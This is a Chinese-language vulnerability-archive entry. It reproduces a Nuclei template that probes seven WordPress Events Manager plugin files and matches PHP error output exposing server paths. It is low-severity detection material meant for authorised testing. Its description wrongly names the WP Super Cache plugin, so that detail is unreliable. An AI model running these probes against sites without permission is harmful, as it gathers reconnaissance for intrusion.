---
title: 'wordpress-events-manager-fpd: WordPress Events Manager - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: wordpress events manager fpd
published: '2026-02-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-events-manager-fpd.yaml
biupoc_url: https://poc.biu.life/ti/Le1XugLYL7bVU33ny-AShj6TYNLgZLXB8Wq2Cvh4aAA_dyEzReueZqT3GoxxR262u4Xppc7MCxS1kA7qQOnKMGD1T87EJQL95sWxpCzBhWvGiixgOdSwJJlc
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-events-manager-fpd.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-events-manager-fpd.yaml
- https://s4e.io/tools/wordpress-events-manager-full-path-disclosure-detection-scanner
- https://cve.imfht.com/poc_detail/6b2cc7d9d29e218d716c798b9993884ea07f5e1d
---

# wordpress-events-manager-fpd: WordPress Events Manager - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Le1XugLYL7bVU33ny-AShj6TYNLgZLXB8Wq2Cvh4aAA_dyEzReueZqT3GoxxR262u4Xppc7MCxS1kA7qQOnKMGD1T87EJQL95sWxpCzBhWvGiixgOdSwJJlc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：wordpress events manager fpd
- **收录日期**：2026-02-24
- **PoC 状态**：Public

## 描述

WordPress WP Super Cache plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wordpress-events-manager-fpd

info:
  name: WordPress Events Manager - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress WP Super Cache plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/events-manager/
  metadata:
    verified: true
    max-request: 1
    publicwww-query: "/plugins/events-manager/"
  tags: debug,wordpress,fpd,vuln,events-manager,wp-plugin

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/events-manager/classes/em-event.php"
      - "{{BaseURL}}/wp-content/plugins/events-manager/classes/em-booking.php"
      - "{{BaseURL}}/wp-content/plugins/events-manager/classes/em-location.php"
      - "{{BaseURL}}/wp-content/plugins/events-manager/classes/em-person.php"
      - "{{BaseURL}}/wp-content/plugins/events-manager/em-functions.php"
      - "{{BaseURL}}/wp-content/plugins/events-manager/widgets/em-events.php"
      - "{{BaseURL}}/wp-content/plugins/events-manager/admin/em-admin.php"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "events-manager")'
          - 'contains_all(body, "Fatal error", "Uncaught Error:") || contains_all(body, "Warning:","failed to open stream")'
        condition: and
# digest: 4a0a00473045022100833f42ecd38ae5b3afdf16ca92a91481268ec6bdd14dd78dcb58fee5b12c17de022019af7a72a59213ce90bba5eab74c0160aab3e16189ba5d2e2b1cd19a4d5bcb96:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wordpress-events-manager-fpd-wordpress-events-manager-full-path-disclosure.yaml`](../../pocs/2026/2026_wordpress-events-manager-fpd-wordpress-events-manager-full-path-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-events-manager-fpd.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wordpress-events-manager-fpd.yaml
- https://s4e.io/tools/wordpress-events-manager-full-path-disclosure-detection-scanner
- https://cve.imfht.com/poc_detail/6b2cc7d9d29e218d716c798b9993884ea07f5e1d
